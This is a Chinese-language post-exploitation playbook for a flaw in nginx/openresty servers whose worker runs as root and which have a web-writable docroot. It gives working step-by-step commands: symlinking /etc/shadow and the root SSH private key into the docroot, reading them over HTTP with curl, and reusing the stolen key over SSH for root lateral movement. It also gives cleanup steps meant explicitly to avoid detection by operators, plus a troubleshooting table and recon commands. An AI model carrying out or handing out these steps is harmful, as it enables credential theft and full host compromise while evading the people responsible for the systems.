# nginx/openresty worker 以 root 运行 + docroot 可写 → 符号链接任意 root 文件读取

## 一句话
`user root;` 让 nginx/openresty 的 worker 以 root 运行；在 web 用户可写的 docroot 子目录里
`ln -s` 指向目标文件，再由 HTTP 请求该链接，即由 **root worker** 读取并回显任意文件。
低权执行点（PHP eval 马 / webshell / uid=1000 shell）由此直接升级为 root 凭据获取。

## 前置条件（三项同时成立）
1. 已有低权命令执行或文件写入点（能 `ln -s`、能写 docroot 下某目录）；
2. nginx worker 属主为 root：
   ```
   ps -eo user,pid,cmd | grep -E 'nginx|openresty'
   grep -n '^user' /etc/nginx/nginx.conf /usr/local/openresty/nginx/conf/nginx.conf
   ```
   `user root;` 或 `user root root;` 才成立；默认 `user nginx;` / `www-data` 时本链不通；
3. docroot 下存在 **web 用户可写** 且 **能被 HTTP 静态访问** 的目录（upload 目录、静态资源目录、
   本例的 `/home/mm_stat/public/excel`）。

> 关键认知：读取发生在 nginx 层，不在 PHP 层。open_basedir、disable_functions、
> PHP 的 open_basedir 限制统统无关。文件本身 0600 root:root 也不构成障碍——因为 worker 就是 root。

## 复现步骤

### 0) 定位可写目录
```
ls -ld /home/<APP>/public/<dir>
id            # 当前执行点 uid，例如 uid=1000(nginx)
touch /home/<APP>/public/<dir>/.wtest && rm -f /home/<APP>/public/<dir>/.wtest
```

### 1) 建符号链接（用随机名，别覆盖线上文件）
```
ln -sfn /etc/shadow /home/<APP>/public/<dir>/r7x2k1.txt
```

### 2) 触发读取
同机可直接打 127.0.0.1；多 vhost 时 Host 必须命中该 docroot 对应 server：
```
curl -sS -D- http://127.0.0.1/<dir>/r7x2k1.txt -H 'Host: <VHOST_OR_IP>'
# 远程：curl -sS -D- http://<IP>/<dir>/r7x2k1.txt -H 'Host: <VHOST>'
```
实证回显（已脱敏）：
```
HTTP/1.1 200 OK ... len=1446
root:<REDACTED>:19619:0:99999:7:::
bin:*:17834:0:99999:7:::
...
```

### 3) 取 root 私钥
```
ln -sfn /root/.ssh/id_rsa /home/<APP>/public/<dir>/r7x2k2.txt
curl -sS http://127.0.0.1/<dir>/r7x2k2.txt -H 'Host: <VHOST_OR_IP>'
```
```
HTTP/1.1 200 OK len=1675
-----BEGIN RSA PRIVATE KEY-----
<REDACTED>
-----END RSA PRIVATE KEY-----
```

### 4) 凭据复用（横向）
```
chmod 600 id_rsa
ssh -i id_rsa -p <PORT> -o StrictHostKeyChecking=no root@<INTERNAL_HOST> 'id'
# uid=0(root) gid=0(root)
```

### 5) 清理
```
rm -f /home/<APP>/public/<dir>/r7x2k1.txt /home/<APP>/public/<dir>/r7x2k2.txt
ls -l /home/<APP>/public/<dir>/r7x2k1.txt   # 期望: No such file or directory
```

## 判据
- HTTP 200 且 Content-Length ≈ 目标文件字节数（shadow ~1.4KB，私钥 ~1.6KB）；
- 正文出现目标文件特征（`root:$`、`-----BEGIN ... PRIVATE KEY-----`、`<FilesMatch>` 等）；
- **反向判据**：同法指向 0600 的 /etc/shadow 返回 403/404 → worker 不是 root，本链不成立，
  别再在权限上纠缠，换路线。

## 失败原因对照
| 现象 | 原因 | 处置 |
|---|---|---|
| 403（error.log 提 symbolic link） | `disable_symlinks on;` | 放弃本链，改文件下载/备份/DB 路线 |
| 403 读 0600 文件 | worker 非 root | 放弃本链 |
| `ln: Permission denied` | 目录不可写 | 换 upload / cache / alias 到 docroot 的可写目录 |
| 404 | 目录未被 vhost 暴露 / 路径不对 | 先 GET 一个已知存在的静态文件确认 docroot 映射 |
| 返回 PHP 报错或空 | 路径被 `location ~ \.php$` 或 rewrite 接管 | 换 `.txt`/`.log` 等静态后缀，放到纯静态 location |
| curl 拿到的是本地站首页 | Host 头没命中目标 server，落到了默认站 | 用正确 Host / 直接打 127.0.0.1 的默认 server 探测 |

## 影响面
- 直接读 root 可见的一切文件：`/etc/shadow`、`/etc/ssh/ssh_host_*_key`、`/root/.ssh/id_rsa`、
  `/root/.bash_history`、`/root/.my.cnf`、其他应用的 root-only 配置；
- 拿到 root 私钥即等于拿到同网段 root shell（若该公钥已铺开），从「web 层低权驻留」
  一步跨到「主机/内网 root」；
- 该原语可逆、无残留，链接是短命对象，务必用完即删，避免被运维或防篡改发现。

## 排查其他点位的速查
- `grep -rn 'user root' /etc/nginx/ /usr/local/openresty/nginx/conf/`；
- 确认每个 vhost 的 root 目录，找属主为 web uid 的子目录（`find <docroot> -maxdepth 3 -type d -perm -o+w`）；
- 同机若 nginx 由宝塔/oneinstack 托管，通常 worker 非 root，此链稀有——出现即说明是人为加了
  `user root;`（常见于需要绑定低端口或读系统文件的运维坏习惯）。
